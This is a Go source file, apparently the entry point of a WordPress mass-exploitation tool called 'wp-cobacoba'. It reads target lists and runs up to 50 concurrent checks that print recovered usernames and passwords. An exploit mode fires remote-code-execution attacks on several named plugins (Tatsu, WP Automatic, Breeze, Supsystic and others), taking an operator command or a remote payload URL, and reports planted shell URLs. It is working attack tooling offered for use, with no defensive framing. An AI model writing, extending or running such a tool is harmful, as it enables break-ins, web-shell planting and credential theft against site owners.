package main

import (
	"bufio"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// BuildTag and Version are stamped at compile time so two binaries are never
// confused, and so -version can tell the operator exactly what they run.
var (
	BuildTag = "dev"
	Version  = "0.0.0"
)

func main() {
	var (
		mode      = flag.String("mode", "menu", "menu | serve | check | exploit")
		host      = flag.String("host", "127.0.0.1", "bind address for serve mode")
		port      = flag.Int("port", 8787, "port for serve mode")
		static    = flag.String("static", "", "directory with index.html/app.js/styles.css (serve mode)")
		file      = flag.String("f", "", "targets file, one per line (check/exploit mode)")
		target    = flag.String("t", "", "single target (check/exploit mode)")
		conc      = flag.Int("c", 50, "concurrency")
		timeout   = flag.Int("timeout", 10, "per-request timeout seconds")
		noCVE     = flag.Bool("no-cve", false, "skip CVE probing")
		jsonOut   = flag.Bool("json", false, "emit JSON only")
		etype     = flag.String("exploit", "tatsu", "exploit type: "+strings.Join(sortedKeys(VulnerablePlugins), "|"))
		cmd       = flag.String("cmd", "id", "command for RCE exploits")
		payload   = flag.String("payload", "", "payload URL for breeze")
		page      = flag.String("page", "", "form page URL for supsystic")
		doUpdate  = flag.Bool("update", false, "git pull + rebuild + reinstall in place")
		doVersion = flag.Bool("version", false, "print version and build")
	)
	flag.Parse()

	if *doVersion {
		printVersion()
		return
	}
	if *doUpdate {
		selfUpdate()
		return
	}

	// bare `wp-cobacoba` with no flags = the numbered terminal menu
	if len(os.Args) == 1 {
		RunMenu()
		return
	}

	switch *mode {
	case "menu":
		RunMenu()
	case "serve":
		Serve(*host, *port, *static)
	case "check":
		runCheck(*file, *target, *conc, *timeout, *noCVE, *jsonOut)
	case "verify":
		runVerify(*file, *target, *conc, *timeout, *jsonOut)
	case "gold":
		runGold(*file, *target, *conc, *timeout, !*noCVE)
	case "exploit":
		runExploit(*file, *target, *etype, *cmd, *payload, *page, *conc, *timeout, *jsonOut)
	default:
		fmt.Fprintf(os.Stderr, "unknown mode %q\n", *mode)
		os.Exit(2)
	}
}

func readTargets(file, single string) []string {
	out := []string{}
	if single != "" {
		out = append(out, single)
	}
	if file == "" {
		return out
	}
	f, err := os.Open(file)
	if err != nil {
		fmt.Fprintf(os.Stderr, "open %s: %v\n", file, err)
		os.Exit(1)
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	return out
}

func runCheck(file, single string, conc, timeoutSec int, noCVE, jsonOut bool) {
	targets := readTargets(file, single)
	if len(targets) == 0 {
		fmt.Fprintln(os.Stderr, "no targets (-t url or -f list.txt)")
		os.Exit(2)
	}
	opt := CheckOptions{
		Timeout:      time.Duration(timeoutSec) * time.Second,
		CheckPlugins: true,
		CheckCVEs:    !noCVE,
	}
	ctx := context.Background()
	results := make([]CheckResult, len(targets))
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	start := time.Now()
	for i, t := range targets {
		wg.Add(1)
		go func(i int, t string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			results[i] = CheckOne(ctx, t, opt)
		}(i, t)
	}
	wg.Wait()
	elapsed := time.Since(start)

	if jsonOut {
		enc := json.NewEncoder(os.Stdout)
		enc.SetEscapeHTML(false)
		_ = enc.Encode(map[string]any{"results": results, "count": len(results)})
		return
	}
	for _, r := range results {
		cves := ""
		for _, c := range r.CVEs {
			if c.Status == "vulnerable" {
				cves += " " + c.CVE
			}
		}
		fmt.Printf("%-9s %-40s %s%s\n", r.Status, truncate(r.URL, 40), creds(r), cves)
	}
	fmt.Printf("\n%d targets in %.2fs -> %.0f checks/s\n", len(results), elapsed.Seconds(),
		float64(len(results))/elapsed.Seconds())
}

func creds(r CheckResult) string {
	if r.Username == "" {
		return ""
	}
	return fmt.Sprintf(" %s:%s", r.Username, r.Password)
}

func runExploit(file, single, etype, cmd, payload, page string, conc, timeoutSec int, jsonOut bool) {
	targets := readTargets(file, single)
	if len(targets) == 0 {
		fmt.Fprintln(os.Stderr, "no targets (-t url or -f list.txt)")
		os.Exit(2)
	}
	ctx := context.Background()
	type row struct {
		Target string        `json:"target"`
		Result ExploitResult `json:"result"`
	}
	rows := make([]row, len(targets))
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	start := time.Now()
	for i, t := range targets {
		wg.Add(1)
		go func(i int, t string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			base := baseURL(t)
			to := time.Duration(timeoutSec+15) * time.Second
			var res ExploitResult
			switch etype {
			case "tatsu":
				res = ExploitTatsu(ctx, base, cmd, to)
			case "wp_automatic":
				res = ExploitWPAutomatic(ctx, base, "", "", to)
			case "breeze":
				res = ExploitBreeze(ctx, base, payload, to)
			case "ccx":
				res = ExploitCCX(ctx, base, to)
			case "contact_form_supsystic":
				p := page
				if p == "" {
					p = base + "/"
				}
				res = ExploitSupsystic(ctx, p, cmd, to)
			default:
				res = ExploitResult{Error: "unknown exploit type " + etype}
			}
			rows[i] = row{Target: t, Result: res}
		}(i, t)
	}
	wg.Wait()
	elapsed := time.Since(start)

	if jsonOut {
		enc := json.NewEncoder(os.Stdout)
		enc.SetEscapeHTML(false)
		_ = enc.Encode(map[string]any{"results": rows, "count": len(rows)})
		return
	}
	ok := 0
	for _, r := range rows {
		if r.Result.Success {
			ok++
			fmt.Printf("[+] %s\n    shell: %s\n", r.Target, r.Result.ShellURL)
			if r.Result.Output != "" {
				fmt.Printf("    out:   %s\n", truncate(strings.ReplaceAll(r.Result.Output, "\n", " "), 160))
			}
			continue
		}
		fmt.Printf("[-] %s  %s\n", r.Target, r.Result.Error)
	}
	fmt.Printf("\n%d/%d successful in %.2fs\n", ok, len(rows), elapsed.Seconds())
}

func staticDir(dir string) string {
	if dir != "" {
		return dir
	}
	// next to the binary, or ../ of the engine dir
	exe, err := os.Executable()
	if err == nil {
		d := filepath.Dir(exe)
		for _, cand := range []string{d, filepath.Join(d, ".."), filepath.Join(d, "..", "..")} {
			if _, err := os.Stat(filepath.Join(cand, "index.html")); err == nil {
				return cand
			}
		}
	}
	if wd, err := os.Getwd(); err == nil {
		for _, cand := range []string{wd, filepath.Join(wd, "..")} {
			if _, err := os.Stat(filepath.Join(cand, "index.html")); err == nil {
				return cand
			}
		}
	}
	return ""
}
